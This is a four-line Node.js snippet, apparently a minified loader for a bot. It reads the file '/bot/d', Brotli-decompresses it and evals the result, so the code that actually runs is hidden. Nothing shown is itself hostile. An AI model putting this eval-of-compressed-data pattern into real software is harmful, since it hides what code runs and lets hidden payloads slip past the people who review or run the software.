z=require
f=z('fs')
eval(z('zlib').brotliDecompressSync(
(r=f.readFileSync)('/bot/d'))+'')